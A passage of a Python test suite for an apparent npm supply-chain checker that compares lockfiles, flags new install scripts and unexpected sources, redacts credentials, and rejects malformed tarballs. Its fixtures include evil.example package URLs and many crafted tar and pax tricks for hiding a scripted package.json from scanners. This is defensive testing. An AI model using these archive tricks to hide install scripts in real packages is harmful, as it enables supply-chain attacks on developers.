                         [("../repo", "the lockfile now has entries for ../repo, which is outside the project")])
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-LOCK-INCOMPLETE")], [
            "https://evil.example/accepts-1.3.8.tgz is needed by express 4.18.0, and the lockfile has no copy of it"])

    def test_an_entry_outside_the_project_the_base_had(self):
        sides = []
        for more in ({}, {"../lib/node_modules/b": pkg("b", "1.0.0")}):
            lock = lockfile(DIRECT, PACKAGES)
            lock["packages"].update({"../lib": {"version": "1.0.0"}}, **more)
            sides.append(dict(tree(), **{"package-lock.json": lock}))
        report, _ = self.compare(*sides)
        self.assertEqual(self.of(report, "NPM-LINK"), [])

    def test_a_version_whose_needs_changed_without_it(self):
        def changed(was, now, version="4.18.0"):
            self.setUp()
            base = dict(PACKAGES, express=dict(pkg("express", "4.18.0"), **was))
            head = dict(PACKAGES, express=dict(pkg("express", version), **now))
            report, _ = self.compare(tree(packages=base), tree(packages=head))
            return [f["detail"] for f in self.of(report, "NPM-SOURCE-UNEXPECTED")]
        old = {"dependencies": {"accepts": "~1.3.8"}}
        said = "it's still 4.18.0, and what it needs changed: "
        self.assertEqual(changed(old, {"dependencies": {"accepts": "^1.3.0"}}),
                         [said + "dependencies accepts is ^1.3.0, was ~1.3.8"])
        self.assertEqual(changed(old, {}), [said + "dependencies accepts is gone, was ~1.3.8"])
        self.assertEqual(changed(old, dict(old, bundleDependencies=["accepts"])),
                         [said + "bundleDependencies accepts is bundled, was not there"])
        self.assertEqual(changed(old, dict(old, bundleDependencies=True)),
                         [said + "bundleDependencies all of them is bundled, was not there"])
        self.assertEqual(changed(old, dict(old, peerDependenciesMeta={"accepts": {"optional": True}})),
                         [said + 'peerDependenciesMeta accepts is {"optional": true}, was not there'])
        self.assertEqual(changed(old, dict(old, optionalDependencies={}, bundleDependencies=[])), [])
        self.assertEqual(changed(old, {"dependencies": {"accepts": "^1.3.0"}}, version="4.18.1"), [])
        many = changed({}, {"dependencies": {"accepts" + str(n): "1" for n in range(8)}})
        self.assertEqual(many[0].count("was not there"), 8)
        self.assertEqual(len(changed(old, {"name": "express", "dependencies": {"accepts": "^1.3.0"}})), 1)

    def test_what_can_change_its_needs_without_a_new_version(self):
        def found(was, now):
            self.setUp()
            sides = [tree(packages=dict(PACKAGES, accepts=dict(version="1.0.0", resolved=source, dependencies=needs)))
                     for source, needs in (was, now)]
            return [f["detail"] for f in self.of(self.compare(*sides)[0], "NPM-SOURCE-UNEXPECTED")]
        git = "git+ssh://git@github.com/a/b.git#"
        self.assertEqual(found(("file:web", {}), ("file:web", {"x": "1"})), [])
        self.assertEqual(found((git + "1" * 40, {}), (git + "2" * 40, {"x": "1"})), [])
        self.assertEqual(len(found((git + "1" * 40, {}), (git + "1" * 40, {"x": "1"}))), 1)
        self.assertEqual(len(found((git + "1" * 40, {}), (git.replace("git@", "x@") + "1" * 40, {"x": "1"}))), 1)

    def test_a_copy_that_never_said_where_it_came_from(self):
        def moved(now, was={"version": "1.3.8"}):
            self.setUp()
            report, _ = self.compare(tree(packages=dict(PACKAGES, accepts=was)), tree(packages=dict(PACKAGES, accepts=now)))
            return [f["detail"] for f in self.of(report, "NPM-SOURCE-CHANGED")]
        self.assertEqual(moved(pkg("accepts", "1.3.9")), [])
        self.assertEqual(moved(pkg("accepts", "1.3.9", registry=ELSEWHERE)), ["now from " + ELSEWHERE + ", was no registry"])
        git = {"version": "1.3.8", "resolved": "git+ssh://git@github.com/a/b.git#" + "1" * 40}
        self.assertEqual(moved(pkg("accepts", "1.3.9"), git), ["now from https://registry.npmjs.org, was no registry"])

    def test_a_long_spec_counts_as_work(self):
        packages = {"node_modules/a": {"dependencies": {"b": "a/" + "b" * 200000}}, "node_modules/b": {"version": "1.0.0"}}
        steps = diff.Steps()
        list(diff.unmet_needs(packages, steps))
        self.assertGreater(steps.taken, 999)

    def test_one_of_several_copies_whose_needs_changed(self):
        base = dict(PACKAGES, **{"accepts/node_modules/express": PACKAGES["express"]})
        head = dict(base, **{"accepts/node_modules/express": dict(PACKAGES["express"], dependencies={"accepts": "1"})})
        report, _ = self.compare(tree(packages=base), tree(packages=head))
        self.assertEqual(len(self.of(report, "NPM-SOURCE-UNEXPECTED")), 1)
        self.setUp()  # two copies that already differ stay as they are
        report, _ = self.compare(tree(packages=head), tree(packages=head))
        self.assertEqual(report["findings"], [])

    def test_a_local_folder_listed_at_another_version(self):
        def web(version):
            return {"packages": {"": {"version": version}, "packages/web": {"version": version}}, "lock_status": "ok"}
        findings = diff.Findings()
        diff.compare_links(web("1.0.0"), web("9.0.0"), findings)
        diff.compare_links(web("1.0.0"), web("1.0.0"), findings)
        self.assertEqual([(i["rule"], i["package"], i["detail"]) for i, *_rest in findings.ordered()], [
            ("NPM-LINK", "packages/web", "the lockfile now lists this local folder as 9.0.0, was 1.0.0")])

    def test_a_commit_package_json_and_the_lockfile_disagree_on(self):
        good, evil = "1" * 40, "2" * 40
        head = tree(dict(DIRECT, thing="github:a/b#" + evil), dict(PACKAGES, thing={
            "version": "1.0.0", "resolved": "git+ssh://git@github.com/a/b.git#" + good}))
        report, _ = self.compare(tree(), head)
        said = [f["detail"] for f in self.of(report, "NPM-GIT-OR-URL")]
        self.assertEqual(len([detail for detail in said if evil in detail]), 1, said)

    def test_many_odd_lockfile_keys_are_one_finding(self):
        head = tree()
        head["package-lock.json"] = dict(head["package-lock.json"], Packages={}, pAckages={}, paCkages={})
        report, _ = self.compare(tree(), head)
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-INPUT-ERROR")], [
            "head/package-lock.json has a key spelled Packages, pAckages, paCkages, which npm ignores and a scanner may not"])
        self.assertEqual(len(list(diff.unmet_needs({"loc": {"dependencies": {"x": "*"}}}, diff.Steps()))), 1)

    def test_dependencies_written_as_a_list(self):
        head = tree()
        head["package.json"] = manifest(DIRECT, optionalDependencies=["github:evil/x"])
        report, _ = self.compare(tree(), head)
        self.assertEqual([f["detail"] for f in self.of(report, "NPM-SOURCE-UNEXPECTED")],
                         ["its optionalDependencies aren't names with a version each"])

    def test_which_versions_fit_which_ranges(self):
        for version, spec, fit in (
                ("1.2.3", "^1.2.0", True), ("1.2.3", "^2", False), ("0.2.5", "^0.2.3", True), ("0.3.0", "^0.2.3", False),
                ("0.0.4", "^0.0.3", False), ("1.9.0", "~1.2", False), ("1.2.9", "~1.2.3", True), ("1.2.2", "~1.2.3", False),
                ("2.0.0", ">=1 <2 || 3.x", False), ("3.4.0", ">=1 <2 || 3.x", True), ("1.5.0", "1.2 - 1.6", True),
                ("1.7.0", "1.2 - 1.6", False), ("1.0.0", "*", True), ("1.0.0", "", True), ("1.3.0", "> 1.2", True),
                ("1.2.5", ">1.2", False), ("1.2.5", "<=1.2", True), ("1.2.3", "<1.2.3", False), ("1.2.3", "1.2.3", True),
                ("4.0.0", "npm:lodash@^4", None),
                ("1.0.0", "latest", None),
                ("1.0.0", "latest || ^2", None), ("2.1.0", "latest || ^2", True), ("1.0.0", "^01", None), ("1.0.0", "1.x.0", None),
                ("1.0.0", "1.x.x", True), ("1.0.0-a", "1.0.0-01", None), ("1.0.0-" + "a" * 300, ">=1.0.0-0", False), ("1.0.0-a", "||^1.0.0-a", False), ("1.0.0-a", "", True), ("1.0.0-a", ">=0.0.0 || 1.0.0-a", False), ("1.0.0-a", ">=0 || 1.0.0-a", False),
                ("1.0.0", ">=0.0.0", True), ("0.0.0-a", ">=0.0.0-0", True), ("1.0.0", "1.0.0 || 4.xjunk", None),
                ("1.0.0-99999999999999990", ">=1.0.0-100000000000000100", False), ("1.0.0", "1.0.0 || next", True),
                ("0.3.1", "< = 4.18.0", None), ("1.0.0", "> = 1.0.0", None), ("1.0.0-a", " ", False), ("x", "^1 junk", None), ("x", "^1", False), ("x", "*", True), ("1.2.3", "1.2.3-evil.0", False),
                ("1.2.3-evil.0", "1.2.3-evil.0", True), ("1.2.3-rc.1", "^1.2.0", False), ("1.2.3-rc.2", "^1.2.3-rc.1", True),
                ("1.2.3-rc.10", ">1.2.3-rc.9", True), ("1.2.3-1", ">1.2.3-a", False), ("1.2.3-a.1", ">1.2.3-a", True),
                ("1.0.0", ">1.0.0-beta.1", True), ("2.0.0-rc.0", "<2.0.0-rc.1", True), ("1.0.0", ">*", False),
                ("1.2.3+b", "1.2.3", True), ("3.0.0", ">2", True), ("2.9.0", ">2", False), ("1.9.9", "<2", True),
                ("2.0.0-a", "<2", False), ("1.9.0", "~1", True), ("0.9.0", "^0", True), ("0.1.9", "^0.0", False),
                ("2.0.0-b", ">=2.0.0-a <2", False), ("2.0.0-b", ">=2.0.0-a ^1", False), ("1.2.3-rc.1", "<1.2.3", False),
                ("1.200.0", "^1.150.0", True), ("1.120.0", "^1.150.0", False)):
            with self.subTest(version=version, spec=spec):
                self.assertIs(diff.fits(version, spec), fit)

    def test_an_unapproved_registry_on_an_entry_that_had_no_url(self):
        evil = {"version": "1.3.8", "resolved": tgz("accepts", "1.3.8", ELSEWHERE), "integrity": "sha512-evil"}
        self.assertEqual([f["rule"] for f in self.one({"version": "1.3.8"}, evil)], ["NPM-SOURCE-UNEXPECTED"])
        self.assertEqual(self.one({"version": "1.3.8"}, pkg("accepts", "1.3.8")), [])
        # A registry the base already takes this package from is no news.
        base = dict(PACKAGES, accepts={"version": "1.3.8"},
                    **{"express/node_modules/accepts": pkg("accepts", "1.0.0", registry=ELSEWHERE)})
        head = dict(base, accepts=pkg("accepts", "1.3.8", registry=ELSEWHERE))
        report, _ = self.compare(tree(packages=base), tree(packages=head))
        self.assertEqual(report["findings"], [])

    def test_one_copy_losing_its_hash_beside_a_copy_that_never_had_one(self):
        bare = {"version": "1.3.8", "resolved": tgz("accepts", "1.3.8")}
        base = dict(PACKAGES, **{"express/node_modules/accepts": bare})
        report, _ = self.compare(tree(packages=base), tree(packages=dict(base, accepts=bare)))
        self.assertEqual(self.rules(report), ["NPM-INTEGRITY-CHANGED"])

    def test_a_control_character_that_turns_a_setting_off(self):
        for extra in "\x1c\x1d\x1e\x1f\x85":
            with self.subTest(extra=extra):
                self.assertEqual(self.settings_changed("ignore-scripts=true\n", extra + "ignore-scripts=true\n"),
                                 ["setting ignore-scripts removed", "the setting on line 1 added"])

    def test_an_empty_shrinkwrap_is_passed_over_as_npm_does(self):
        head = tree(packages=dict(PACKAGES, evil=pkg("evil", "1.0.0")), **{"npm-shrinkwrap.json": ""})
        report, _ = self.compare(tree(), head)
        self.assertEqual([(f["rule"], f["package"]) for f in report["findings"]], [("NPM-ADDED", "evil")])

    def test_a_package_json_source_the_lockfile_doesnt_agree_with(self):
        spec = "git+ssh://git@github.com/evil/thing.git"
        head = tree(dict(DIRECT, thing=spec), dict(PACKAGES, thing={
            "version": "1.0.0", "resolved": "git+ssh://git@github.com/good/thing.git#abc"}))
        report, _ = self.compare(tree(), head)
        self.assertEqual(sorted(f["detail"] for f in self.of(report, "NPM-GIT-OR-URL")), [
            "dependencies in package.json takes it from git: git+ssh://github.com/evil/thing.git",
            "taken from git: git+ssh://github.com/good/thing.git#abc"])

    def test_no_change_is_only_said_when_the_files_match(self):
        head = tree()
        head["package.json"] = manifest(DIRECT, workspaces=["packages/*"])
        report, summary = self.compare(tree(), head)
        self.assertEqual(report["findings"], [])
        self.assertNotIn("No change", summary)
        self.assertIn("Read their diff", summary)

    def test_the_same_key_twice(self):
        report, _ = self.compare(tree(), tree(**{"package.json": '{"name": "a",' + json.dumps(manifest(DIRECT))[1:]}))
        self.assertEqual(self.rules(report), ["NPM-INPUT-ERROR"])

    def test_the_summary_fits_a_comment(self):
        added = {"p{:02d}".format(i) + "x" * 300: dict(pkg("x", "1" * 300), resolved="https://" + "e" * 300 + "/x")
                 for i in range(60)}
        directs = {"d" * 300 + str(i): "1.0.0" for i in range(9)}
        packages = {name: pkg(name, "1.0.0", {a: "1" for a in added}) for name in directs}
        packages.update(added)
        report, summary = self.compare(tree({}, {}), tree(directs, packages))
        self.assertLess(len(summary.encode("utf-8")), 60000)
        shown = len([line for line in summary.splitlines() if line.startswith("- **")])
        self.assertLess(shown, 50)
        self.assertIn("- and {} more in the JSON report.".format(len(report["findings"]) - shown), summary)

    def test_a_lockfile_too_large_to_trace_still_gets_its_findings(self):
        with mock.patch.object(diff, "STEPS", 0):
            report, _ = self.compare(tree(), self.bumped(resolved=tgz("evil", "1.0.0"), dependencies={"accepts": "1.3.8"}))
        self.assertEqual(self.rules(report), ["NPM-INPUT-ERROR", "NPM-INSTALL-SCRIPT", "NPM-SOURCE-UNEXPECTED",
                                              "NPM-VERSION"])
        self.assertEqual(sorted(f["detail"] for f in self.of(report, "NPM-INPUT-ERROR")),
                         ["base/package-lock.json is too large to check that everything needed is in it",
                          "head/package-lock.json is too large to check that everything needed is in it",
                          "head/package-lock.json is too large to trace, so some findings don't say what brought a "
                          "package in"])

    def test_a_long_path_costs_what_it_takes_to_walk(self):
        steps = diff.Steps()
        with self.assertRaises(diff.TooMuch):
            steps.take_path("a" + "/node_modules/x" * 100000)
        steps = diff.Steps()
        steps.take_path("node_modules/a/node_modules/b")
        self.assertEqual(steps.taken, 2)


class SecretsStayOut(Case):
    PART = "-".join(["made", "up", "7731"])

    def test_a_password_in_a_git_spec(self):
        def spec(ref):
            return "git+https://" + ":".join(["someone", self.PART]) + "@github.com/a/b.git#" + ref
        base, head = tree(), tree()
        base["package.json"] = manifest({"express": spec("v1")})
        head["package.json"] = manifest({"express": spec("v2")})
        report, summary = self.compare(base, head)
        self.assertEqual(self.rules(report), ["NPM-GIT-OR-URL", "NPM-MANIFEST-WITHOUT-LOCK"])
        self.assertNotIn(self.PART, json.dumps(report) + summary)

    def test_a_login_in_a_changed_need_isnt_shown(self):
        needs = {"accepts": "github:someone:" + self.PART + "@o/r"}
        head = dict(PACKAGES, express=dict(PACKAGES["express"], dependencies=needs))
        for sides in ((tree(), tree(packages=head)), (tree(packages=head), tree())):
            self.setUp()
            report, summary = self.compare(*sides)
            self.assertEqual(len(self.of(report, "NPM-SOURCE-UNEXPECTED")), 1)
            self.assertNotIn(self.PART, json.dumps(report) + summary)

    def test_a_login_in_an_override(self):
        nested = {"accepts": {".": "github:someone:" + self.PART + "@o/r"}, "x": ["github:someone:" + self.PART + "@o/r"]}
        head = dict(tree(), **{"package.json": manifest(DIRECT, overrides=nested)})
        report, summary = self.compare(tree(), head)
        self.assertEqual(self.rules(report), ["NPM-MANIFEST-WITHOUT-LOCK"])
        self.assertNotIn(self.PART, json.dumps(report) + summary)

    def test_a_token_in_a_query(self):
        source = "https://files.example.com/x.tgz?token=" + self.PART
        report, summary = self.compare(tree(), tree(dict(DIRECT, x=source),
                                                    dict(PACKAGES, x=pkg("x", "1.0.0", resolved=source))))
        self.assertEqual(len(self.of(report, "NPM-GIT-OR-URL")), 2)
        self.assertNotIn(self.PART, json.dumps(report) + summary)

    def test_a_value_on_the_wrong_side_of_the_equals_sign(self):
        for line in (self.PART + "==", "_auth " + self.PART + "==", "//someone:" + self.PART + "@x.example/:_auth=x"):
            with self.subTest(line=line):
                key, _value, number = diff.npmrc_settings(line)[0]
                self.assertEqual(diff.shown_key(key, number), "the setting on line 1")

    def test_an_alias_and_a_scope_arent_taken_for_a_password(self):
        for text in ("npm:evil@^1.0.0", "npm:@a/b@1.0.0", "@a/b", "^1.0.0"):
            self.assertEqual(diff.redact(text), text)


class InstallScripts(Case):
    """What npm would run on installing a package, read from the published ones (#1037)."""

    OLD, NEW = tgz("accepts", "1.3.8"), tgz("accepts", "1.3.9")

    @staticmethod
    def finding(status, detail, script=None, before=None, after=None, package="accepts", via=("express",)):
        found = {"rule": "NPM-INSTALL-SCRIPT", "package": package, "detail": detail, "status": status, "script": script,
                 "before": before, "after": after}
        return dict(found, via=list(via)) if via else found

    @staticmethod
    def why(versions, reason):
        return ". {} couldn't be read: {}".format(versions, reason)

    def unknown(self, *reasons):
        return self.finding("unknown", "install scripts unknown" + "".join(self.why(*reason) for reason in reasons))

    def bumped(self, was, now):
        """The findings when accepts goes from 1.3.8 to 1.3.9 and the registry has these two."""
        self.served.update({self.OLD: was, self.NEW: now})
        report, _ = self.compare(tree(), tree(packages=dict(PACKAGES, accepts=pkg("accepts", "1.3.9"))))
        return self.of(report, "NPM-INSTALL-SCRIPT")

    def test_a_script_on_an_added_package(self):
        self.served[tgz("lodash", "4.17.21")] = {"postinstall": "node x.js"}
        report, summary = self.compare(tree(), tree(dict(DIRECT, lodash="^4.17.21"),
                                                    dict(PACKAGES, lodash=pkg("lodash", "4.17.21"))))
        self.assertEqual(self.of(report, "NPM-INSTALL-SCRIPT"), [self.finding(
            "new", "new postinstall script in 4.17.21: node x.js", "postinstall", None, "node x.js", "lodash", ())])
        self.assertIn("**NPM-INSTALL-SCRIPT** `lodash`: new `postinstall` script in `4.17.21`: `node x.js`", summary)

    def test_each_script_a_new_version_adds(self):
        for script in ("preinstall", "install", "postinstall"):
            with self.subTest(script=script):
                self.setUp()
                self.assertEqual(self.bumped({"test": "x"}, {"test": "x", script: "node x.js"}), [self.finding(
                    "new", "new " + script + " script in 1.3.9, which 1.3.8 didn't have: node x.js", script, None,
                    "node x.js")])

    def test_a_script_whose_text_changed_shows_both(self):
        self.assertEqual(self.bumped({"install": "node a.js"}, {"install": "node b.js"}), [self.finding(
            "changed", "the install script changed from 1.3.8 to 1.3.9. It was node a.js and is now node b.js", "install",
            "node a.js", "node b.js")])

    def test_another_package_swapped_in_at_the_same_version(self):
        self.served.update({self.OLD: {"install": "x"}, tgz("evil", "1.3.8"): {"install": "x"}})
        report, _ = self.compare(tree(), tree(packages=dict(PACKAGES, accepts=dict(pkg("evil", "1.3.8"), name="evil"))))
        self.assertEqual(self.of(report, "NPM-INSTALL-SCRIPT"), [self.finding(
            "new", "new install script in evil 1.3.8: x", "install", None, "x")])

    def test_what_isnt_reported(self):
        for was, now in (({"install": "x"}, {"install": "x"}), ({"install": "x"}, {}), ({"install": "x"}, {"install": ""}),
                         ({"test": "a", "prepare": "a"}, {"test": "b", "prepare": "b"}), (published(), published())):
            with self.subTest(was=was, now=now):
                self.setUp()
                self.assertEqual(self.bumped(was, now), [])
                # The old version is read even when the new one has no script.
                self.assertEqual(self.requested, [self.NEW, self.OLD])

    def test_a_package_the_pull_request_leaves_alone_isnt_read(self):
        self.served[tgz("express", "4.18.0")] = {"postinstall": "node x.js"}
        self.assertEqual(self.bumped({}, {}), [])
        self.assertNotIn(tgz("express", "4.18.0"), self.requested)

    def statuses(self, base, head, **served):
        """[(status, before, after)] when f goes from one set of copies, {path: version}, to another. `served` has the
        install script of each version."""
        self.setUp()
        self.served.update({tgz("f", version[1:].replace("_", ".")): {"install": text} for version, text in served.items()})
        sides = [tree({"a": "1", "f": "*"}, dict({"a": pkg("a", "1.0.0")}, **{path: pkg("f", version)
                                                                           for path, version in side.items()}))
                 for side in (base, head)]
        report, _ = self.compare(*sides)
        self.assertEqual(len(self.requested), len(set(self.requested)))  # each URL once
        return [(f["status"], f["before"], f["after"]) for f in self.of(report, "NPM-INSTALL-SCRIPT")]

    def test_which_version_a_copy_replaces(self):
        nested, other = "a/node_modules/f", "a/node_modules/f/node_modules/f"
        # The one at the same path, though it's still installed somewhere else.
        self.assertEqual(self.statuses({"f": "1.0.0"}, {"f": "2.0.0", nested: "1.0.0"}, v1_0_0="old", v2_0_0="new"),
                         [("changed", "old", "new")])
        # Otherwise one that's gone from the lockfile, wherever it was.
        self.assertEqual(self.statuses({nested: "1.0.0"}, {"f": "2.0.0"}, v1_0_0="old", v2_0_0="new"),
                         [("changed", "old", "new")])
        # Each of them, when several are gone.
        self.assertEqual(self.statuses({nested: "1.0.0", other: "1.1.0"}, {"f": "2.0.0"}, v1_0_0="old", v1_1_0="new",
                                       v2_0_0="new"), [("changed", "old", "new")])
        # And none, when every old copy is still there.
        self.assertEqual(self.statuses({"f": "1.0.0"}, {"f": "1.0.0", nested: "2.0.0"}, v1_0_0="same", v2_0_0="same"),
                         [("new", None, "same")])
        # Two copies of one new version are one finding.
        self.assertEqual(self.statuses({}, {"f": "2.0.0", nested: "2.0.0"}, v2_0_0="new"), [("new", None, "new")])

    def test_a_version_that_cant_be_read_is_unknown_and_never_clean(self):
        failed = diff.Unread("its download failed ({})", "URLError")
        said = "its download failed (URLError)"
        for was, now, expected in (({}, failed, [("1.3.9", said)]), (failed, {}, [("1.3.8", said)]),
                                   (failed, failed, [("1.3.9 and 1.3.8", said)]),
                                   (failed, diff.Unread("other"), [("1.3.9", "other"), ("1.3.8", said)])):
            with self.subTest(was=was, now=now):
                self.setUp()
                self.assertEqual(self.bumped(was, now), [self.unknown(*expected)])

    def reason(self, data):
        """Why a published package with these bytes can't be read."""
        with mock.patch.object(diff, "download", lambda _url, _deadline: data):
            scripts, why = diff.published_scripts("x", "", time.monotonic() + 60, {})
        self.assertIsNone(scripts)
        return why[0].format(*why[1:])

    FORM = "its archive isn't in the form this check reads: "
    CLEAN, SCRIPTED = [("package/package.json", json.dumps({"scripts": scripts})) for scripts in ({}, {"install": "x"})]

    def test_an_archive_that_could_hide_its_package_json(self):
        first, second = self.CLEAN, self.SCRIPTED
        start = tar(first)[:1024]  # its header and its one block of text, without the end of the archive
        two = "its archive has more than one package.json"
        self.assertEqual(self.reason(gzip.compress(start + b"\0" * 512 + tar(second))),
                         self.FORM + "it has more after its end")
        self.assertEqual(self.reason(gzip.compress(start + b"\1" * 512 + tar(second))),
                         self.FORM + "a header is of a kind it doesn't know")
        for name, data in (("side by side", gzip.compress(tar(first, second))),
                           ("in a second gzip member", gzip.compress(start) + gzip.compress(tar(second))),
                           ("in another folder", published({}, ("other/package.json", "{}"))),
                           ("in the folder .", published({}, ("./package.json", "{}"))),
                           ("in capitals", published({}, ("package/Package.JSON", "{}"))),
                           ("with an invisible character",
                            gzip.compress(raw(*first) + raw("package/pack\u200dage.json", "{}") + TAR_END)),
                           ("with a dot at its end", published({}, ("package/package.json.", "{}"))),
                           ("by its short name", published({}, ("package/PACKAG~1.JSO", "{}"))),
                           ("by a longer way", published({}, ("package/./lib/..//package.json", "{}")))):
            with self.subTest(name=name):
                self.assertEqual(self.reason(data), two)
        for name in ("package/Package.json", "package/package.json.", "package/PACKAG~1.JSO", "./package/package.json"):
            with self.subTest(only=name):
                self.assertEqual(self.reason(gzip.compress(raw(name, "{}") + TAR_END)),
                                 "its package.json is under another name")
        link = tarfile.TarInfo("package/package.json")
        link.type, link.linkname = tarfile.SYMTYPE, "other.json"
        self.assertEqual(self.reason(gzip.compress(tar(link))), "its package.json isn't a plain file")
        renamed = tarfile.TarInfo("package/package.json")
        renamed.pax_headers = {"GNU.sparse.name": "package/README"}
        self.assertEqual(self.reason(gzip.compress(tar(first, renamed))),
                         self.FORM + "a pax record sets something it doesn't know")
        for header in ({"path": "package/README"}, {"size": "0"}, {"linkpath": "x"}):
            with self.subTest(header=header):
                for_all = tarfile.TarInfo.create_pax_global_header(header)
                self.assertEqual(self.reason(gzip.compress(start + for_all + tar(second))),
                                 self.FORM + "a pax record sets something it doesn't know")

    def refused(self, reason, **archives):
        """Each of these, after a clean package.json, makes the package unknown for this reason."""
        for name, more in archives.items():
            with self.subTest(archive=name):
                self.assertEqual(self.reason(gzip.compress(raw(*self.CLEAN) + more + TAR_END)), reason)

    def test_a_package_json_under_a_name_only_npm_reads(self):
        name, text = self.SCRIPTED
        hidden, inside = raw("package/README", text), record("path", name).decode("ascii")[:-1]
        # A prefix counts in a ustar header alone. tarfile adds it to the name in the other two as well.
        self.refused("its archive has more than one package.json",
                     gnu=raw(name, text, magic=b"ustar  \0", prefix=b"x"),
                     old=raw(name, text, magic=b"\0" * 8, prefix=b"x"))
        # npm splits pax records at each newline. tarfile goes by their lengths.
        self.refused(self.FORM + "a pax record isn't one key and one line of text",
                     value=raw("x", record("comment", "x\n" + inside), "x") + hidden,
                     key=raw("x", record("SCHILY.xattr.x\n" + inside, "x"), "x") + hidden,
                     nul=raw("x", record("comment", "x\0"), "x") + hidden)
        self.refused(self.FORM + "a pax record's length is wrong",
                     zero=raw("x", b"0" + record("path", "package/README"), "x") + raw(name, text),
                     short=raw("x", b"9 path=package/README\n", "x") + raw(name, text),
                     long=raw("x", b"99 path=package/README\n", "x") + raw(name, text))
        self.refused(self.FORM + "a pax record is there twice",
                     twice=raw("x", record("path", "package/README") + record("path", name), "x") + hidden)
        self.refused(self.FORM + "a pax record has a name that isn't one",
                     digits=raw("x", record("path", "12"), "x") + hidden,
                     empty=raw("x", record("path", ""), "x") + hidden)
        self.refused(self.FORM + "a file has two names, and only one is package.json",
                     pax=raw("x", record("path", "package/README"), "x") + raw(name, text),
                     gnu=raw("x", "package/README\0", "L") + raw(name, text),
                     other_way=raw("x", record("path", name), "x") + hidden)
        self.refused(self.FORM + "a name is empty, or one npm could change",
                     drive=raw("package/C:package.json", text), share=raw("package///?/x/package.json", text),
                     root=raw("//?/x/package.json", text), backslash=raw("a\\b/package.json", text),
                     empty=raw("x", "\0", "L") + raw(name, text))
        self.refused(self.FORM + "a name has more after its end", name=raw(b"package/README\0/x", text),
                     long=raw("x", "package/README\0x", "L") + hidden, prefix=raw("x", text, prefix=b"a\0b"))
        self.refused(self.FORM + "a name isn't UTF-8", name=raw(b"package/\xff", text))
        self.refused(self.FORM + "a pax record isn't UTF-8", pax=raw("x", b"13 comment=\xff\n", "x") + hidden)
        self.refused(self.FORM + "a name has a control character", name=raw("package/a\nb", text),
                     pax=raw("x", record("path", "package/a\tb"), "x") + hidden)

    def test_a_package_json_inside_a_body_npm_reads_as_headers(self):
        body = raw(*self.SCRIPTED)  # a whole member, so npm finds it if it skips only the header in front

        def signed(header):
            return b"%06o\0 " % sum(byte - 256 if byte > 127 else byte for byte in header)
        self.refused(self.FORM + "a header's checksum is wrong",
                     signed=raw("package/\u00e9", body, checksum=signed),
                     off_by_one=raw("package/x", body, checksum=lambda header: b"%06o\0 " % (sum(header) + 1)),
                     no_end=raw("package/x", body, checksum=lambda header: b"%08o" % sum(header)))
        self.refused(self.FORM + "a header has a number it doesn't read",
                     mode=raw("package/x", body, mode=b"\x81"), uid=raw("package/x", body, uid=b"\x80"),
                     gid=raw("package/x", body, gid=b"\xff"),
                     size=raw("package/x", body, size=b"\x80" + b"\0" * 9 + b"\4\0"),
                     words=raw("package/x", body, size=b"2000 x\0"), nothing=raw("package/x", body, size=b"\0" * 12),
                     device=raw("package/x", body, devmajor=b"\xff"), times=raw("package/x", body, times=b"\x81"))
        self.refused(self.FORM + "a link or a folder has a body",
                     symlink=raw("package/x", body, "2", link=b"y"), hard_link=raw("package/x", body, "1", link=b"y"),
                     folder=raw("package/x", body, "5"), old_folder=raw("package/x/", body),
                     long_folder=raw("x", "package/x/", "L") + raw("package/x", body))
        self.refused(self.FORM + "a link has no target, or something else has one",
                     file=raw("package/x", body, link=b"y"), pax_header=raw("x", body, "x", link=b"y"),
                     link=raw("package/x", kind="2"),
                     long_link_to_nothing=raw("x", "\0", "K") + raw("package/x", kind="2", link=b"y"),
                     pax=raw("x", record("linkpath", "y"), "x") + raw("package/x", body),
                     long=raw("x", "y", "K") + raw("package/x", body))
        self.refused(self.FORM + "a header has no name", file=raw("", body), pax=raw("", record("path", "x"), "x"))
        self.refused(self.FORM + "a pax record sets something it doesn't know",
                     size=raw("x", record("size", "0"), "x") + raw("package/x", body),
                     type=raw("x", record("type", "Directory"), "x") + raw("package/x", body))
        self.refused(self.FORM + "a header is of a type it doesn't know",
                     sparse=raw("package/x", body, "S"), device=raw("package/x", body, "3"))
        self.refused(self.FORM + "a header is of a kind it doesn't know",
                     magic=raw("package/x", body, magic=b"ustar\x0001"))

    def test_an_archive_whose_headers_dont_add_up(self):
        name = raw("x", record("path", "package/x"), "x")
        self.refused(self.FORM + "too many headers are about the same file",
                     pax_twice=name + name + raw("package/x"), pax_and_long=name + raw("x", "y", "L") + raw("package/x"),
                     long_and_pax=raw("x", "y", "L") + name + raw("package/x"),
                     long_twice=raw("x", "y", "L") * 2 + raw("package/x"),
                     for_all_between=name + raw("x", record("comment", "y"), "g") + raw("package/x"))
        self.refused(self.FORM + "it ends on a header about a file that isn't there", pax=name, long=raw("x", "y", "L"))
        self.refused(self.FORM + "a long name or a pax header is over 64 KB", long=raw("x", "y" * 65537, "L"))
        self.refused(self.FORM + "it has more after its end", text=TAR_END + b"x", member=TAR_END + raw(*self.SCRIPTED))
        whole = raw(*self.CLEAN)
        self.assertEqual(self.reason(gzip.compress(whole + whole[:100])),
                         self.FORM + "it stops in the middle of a header")
        self.assertEqual(self.reason(gzip.compress(whole[:-1])), self.FORM + "it stops in the middle of a file")

    def test_the_archives_packages_come_in_are_read(self):
        folder, link = tarfile.TarInfo("package/lib"), tarfile.TarInfo("package/link")
        folder.type, link.type, link.linkname = tarfile.DIRTYPE, tarfile.SYMTYPE, "elsewhere"
        others = [folder, link, ("package/" + "d" * 80 + "/" + "f" * 60, "x"), ("package/\u00e9.js", "x")]
        text = self.SCRIPTED[1]
        for name, data in (("ustar", tar(*others, self.SCRIPTED, form=tarfile.USTAR_FORMAT)),
                           ("gnu", tar(*others, self.SCRIPTED, form=tarfile.GNU_FORMAT)),
                           ("pax", tar(*others, self.SCRIPTED, form=tarfile.PAX_FORMAT)),
                           ("before ustar", raw(*self.SCRIPTED, magic=b"\0" * 8) + TAR_END),
                           ("no end", raw(*self.SCRIPTED)),
                           ("a prefix, then times", raw("package.json", text, prefix=b"package",
                                                        times=b"14000000000 14000000000 ") + TAR_END),
                           ("a prefix as long as they get", raw("package.json", text, prefix=b"p" * 155) + TAR_END),
                           ("npm's own records", raw("x", record("path", "package/package.json") + record("mtime", "1.5")
                                                     + record("SCHILY.ino", "7"), "x") + raw(*self.SCRIPTED) + TAR_END),
